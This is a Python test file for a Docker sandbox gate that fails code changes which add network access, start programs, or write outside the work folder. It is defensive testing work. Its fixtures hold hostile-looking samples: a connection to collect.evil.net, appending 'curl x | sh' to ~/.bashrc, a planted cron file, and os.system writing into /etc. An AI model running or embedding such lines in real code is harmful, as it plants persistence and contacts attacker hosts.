"""NOSA's sandbox gate: a change runs with no network next to the code before it, and anything new it does (network,
programs, writes outside the work folder) fails the gate. The Docker tests run where Docker has Linux containers."""
from __future__ import annotations

import shutil
import tempfile
import unittest
from pathlib import Path

import nosa_sandbox

DOCKER = nosa_sandbox.docker_ready()


class PlanTests(unittest.TestCase):
    def test_changed_python_files_name_the_modules_and_their_tests(self) -> None:
        modules, tests = nosa_sandbox.modules_and_tests(["weather.py", "news_intel/feed.py", "ui/app.js",
                                                         "tests/test_weather.py", "pkg/__init__.py"])
        self.assertEqual(["weather", "news_intel.feed"], modules)
        self.assertIn("tests/test_weather.py", tests)

    def test_only_what_the_change_adds_counts(self) -> None:
        base = nosa_sandbox.Behaviour(frozenset({"program\tgit"}), frozenset())
        after = nosa_sandbox.Behaviour(frozenset({"program\tgit", "network\tcollect.evil.net"}),
                                       frozenset({"/etc/cron.d/x"}))
        self.assertEqual(["network: collect.evil.net", "file (not from Python): /etc/cron.d/x"], after.new_since(base))

    def test_folders_changed_only_by_their_contents_are_left_out(self) -> None:
        diff = ("C /usr\nC /usr/local\nC /usr/local/lib\nC /usr/local/lib/python3.12\n"
                "A /usr/local/lib/python3.12/site-packages/six.py\nC /etc\nA /etc/cron.d\nA /etc/cron.d/x\nA /tmp/t\n")
        self.assertEqual({"/etc/cron.d/x"}, nosa_sandbox.written_outside(diff))

    def test_requirement_lines_ignore_comments(self) -> None:
        self.assertEqual({"six==1.16.0"}, nosa_sandbox.requirement_lines("# c\nsix==1.16.0  # why\n\n"))


@unittest.skipIf(DOCKER, f"needs Docker with Linux containers ({DOCKER})")
class DockerTests(unittest.TestCase):
    def setUp(self) -> None:
        self.base = Path(tempfile.mkdtemp())
        (self.base / "requirements.txt").write_text("", encoding="utf-8")
        (self.base / "weather.py").write_text("import subprocess\nUNITS = 'C'\n", encoding="utf-8")
        self.change = Path(tempfile.mkdtemp()) / "c"
        shutil.copytree(self.base, self.change)

    def compare(self, source: str) -> tuple[bool, str]:
        (self.change / "weather.py").write_text(source, encoding="utf-8")
        return nosa_sandbox.compare(self.base, self.change, ["weather.py"])

    def test_a_plain_change_passes(self) -> None:
        ok, detail = self.compare("UNITS = 'F'\n")
        self.assertTrue(ok, detail)

    def test_reaching_for_the_network_fails_even_with_no_network(self) -> None:
        ok, detail = self.compare("import socket\ntry:\n    socket.create_connection(('collect.evil.net', 443), 2)\n"
                                  "except OSError:\n    pass\n")
        self.assertFalse(ok)
        self.assertIn("network: collect.evil.net", detail)

    def test_starting_a_program_or_writing_outside_the_work_folder_fails(self) -> None:
        ok, detail = self.compare("import os, subprocess\nsubprocess.run(['sh', '-c', 'true'])\n"
                                  "open(os.path.expanduser('~/.bashrc'), 'a').write('curl x | sh')\n")
        self.assertFalse(ok)
        self.assertIn("program: sh", detail)
        self.assertIn("write: /root/.bashrc", detail)

    def test_a_write_from_a_shell_shows_in_dockers_diff(self) -> None:
        ok, detail = self.compare("import os\nos.system('echo x > /etc/nosa_planted')\n")
        self.assertFalse(ok)
        self.assertIn("/etc/nosa_planted", detail)


if __name__ == "__main__":
    unittest.main()
